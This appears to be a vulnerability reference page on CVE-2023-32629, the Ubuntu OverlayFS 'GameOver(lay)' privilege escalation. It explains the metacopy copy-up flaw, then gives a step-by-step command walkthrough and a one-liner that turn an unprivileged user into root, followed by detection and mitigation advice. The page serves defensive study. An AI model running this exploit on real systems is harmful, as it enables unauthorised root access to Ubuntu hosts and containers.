# overlayfs GameOver(lay) Ubuntu LPE (CVE-2023-32629)

> The companion GameOver(lay) bug: with `metacopy=on`, Ubuntu's OverlayFS copies only inode metadata (including `security.capability`) via `ovl_copy_up_meta_inode_data`, again through the permission-skipping `ovl_do_setxattr`, so a file capability set in a user-namespace overlay is written unscoped onto the upper file.

## Mechanism

!!! note "Why it works"
    CVE-2023-32629 is the second of the two **GameOver(lay)** vulnerabilities
    reported by Wiz Research, paired with CVE-2023-2640. Both are Ubuntu-only and
    share the same root flaw — Ubuntu's overlay copy-up writes extended
    attributes through `ovl_do_setxattr`, which on Ubuntu kernels resolves to
    `__vfs_setxattr_noperm` and therefore skips the `cap_convert_nscap`
    conversion / `CAP_SETFCAP` permission check that mainline `vfs_setxattr`
    performs. The result is that a `security.capability` xattr set inside an
    unprivileged user namespace is carried onto the host-side upper file
    **unscoped** (valid in the init user namespace).

    What distinguishes CVE-2023-32629 from its sibling is the **trigger path**.
    It hits `ovl_copy_up_meta_inode_data()`, the routine used when the overlay is
    mounted with **`metacopy=on`**. With metacopy enabled, OverlayFS first
    copies up only an inode's *metadata* — owner, mode, and xattrs — leaving the
    data lazily copied on first write. Because that metadata copy includes
    `security.capability` and routes through the same unsafe `ovl_do_setxattr`,
    the capability is propagated without re-scoping, even though only metadata
    moved. This is a separate reachable sink in the copy-up machinery, which is
    why it was assigned its own CVE.

    Conceptually the two CVEs answer "which copy-up code path writes the xattr
    insecurely":

    - CVE-2023-2640 — the ordinary full copy-up xattr path (`ovl_copy_xattr`).
    - CVE-2023-32629 — the metacopy metadata-only path
      (`ovl_copy_up_meta_inode_data`).

    Either path lets an unprivileged user manufacture a host binary carrying
    `cap_setuid` (or any capability) and then escalate to root by calling
    `setuid(0)`.

## Walkthrough

The practical exploitation is essentially identical to CVE-2023-2640; the
difference is that the overlay is mounted with `metacopy=on` so that the
metadata-copy path is exercised. The public GameOver(lay) PoC scripts trigger
both CVEs with the same overlay flow.

1. Enter a user + mount namespace so an unprivileged user can mount and use
   `setcap`:

```console
$ unshare -rm
# id
uid=0(root) gid=0(root) groups=0(root),65534(nogroup)
```

2. Seed the lower layer and attach a real file capability:

```console
# mkdir -p l u w m
# cp test l/
# setcap cap_setuid+eip l/test
# getcap l/test
l/test cap_setuid=eip
```

3. Mount the overlay with metadata-only copy-up enabled:

```console
# mount -t overlay overlay \
    -o rw,metacopy=on,lowerdir=l,upperdir=u,workdir=w m
```

4. Trigger a metadata copy-up (a metadata-only change such as `chmod`/`touch`),
   which copies the capability xattr to the upper inode via the unsafe path:

```console
# touch m/test
# getcap u/test
u/test cap_setuid=eip
```

5. Execute the now-capable upper file (on the host fs) and escalate:

```console
# u/test        # payload: setuid(0); execve("/bin/sh", ...)
# id
uid=0(root) gid=0(root) groups=0(root)
```

The well-known one-liner form (without explicit `metacopy=on`, which still
reaches the shared `ovl_do_setxattr` sink) is:

```sh
unshare -rm sh -c "mkdir -p l u w m && cp test l/ && \
  setcap cap_setuid+eip l/test && \
  mount -t overlay overlay -o rw,lowerdir=l,upperdir=u,workdir=w m && \
  touch m/test && u/test && id;"
```

!!! warning "Affected versions"
    Ubuntu-specific. Same fleet as CVE-2023-2640 — Ubuntu 23.04 (`6.2.0`),
    22.10 (`5.19.0`), 22.04 LTS (`5.19.0`/`6.2.0`), and earlier series carrying
    the SAUCE OverlayFS patches; `5.4.0` is affected, while Ubuntu 20.04's
    `5.15.0` is not. Non-Ubuntu kernels are unaffected.

## Detection

- Overlay mounts using `metacopy=on` created by unprivileged processes inside a
  user namespace.
- A `security.capability` xattr appearing on an upper-layer file shortly after a
  metadata-only copy-up.
- Non-root execution of a file with file capabilities followed by `setuid(0)`.

## Mitigation

- Apply the Ubuntu USN kernel updates that restore the permission/scoping check
  in the copy-up xattr path for both GameOver(lay) CVEs.
- Disable unprivileged user namespaces
  (`kernel.unprivileged_userns_clone=0`, or on newer Ubuntu
  `kernel.apparmor_restrict_unprivileged_userns=1`).
- Restrict `mount` and capability-setting syscalls in container seccomp/AppArmor
  profiles.

## References

- [GameOver(lay): Ubuntu OverlayFS vulnerability impacts 40% of Ubuntu workloads — Wiz](https://www.wiz.io/blog/ubuntu-overlayfs-vulnerability)
- [GameOver(lay) — Local Privilege Escalation in Ubuntu Kernel — ProjectDiscovery](https://projectdiscovery.io/blog/gameover-lay-local-privilege-escalation-in-ubuntu-kernel)
- [New Container Exploit: Rooting Non-Root Containers with GameOver(lay) — Cloud Security Alliance](https://cloudsecurityalliance.org/blog/2023/10/17/new-container-exploit-rooting-non-root-containers-with-cve-2023-2640-and-cve-2023-32629-aka-gameover-lay)
- [g1vi/CVE-2023-2640-CVE-2023-32629 PoC](https://github.com/g1vi/CVE-2023-2640-CVE-2023-32629)
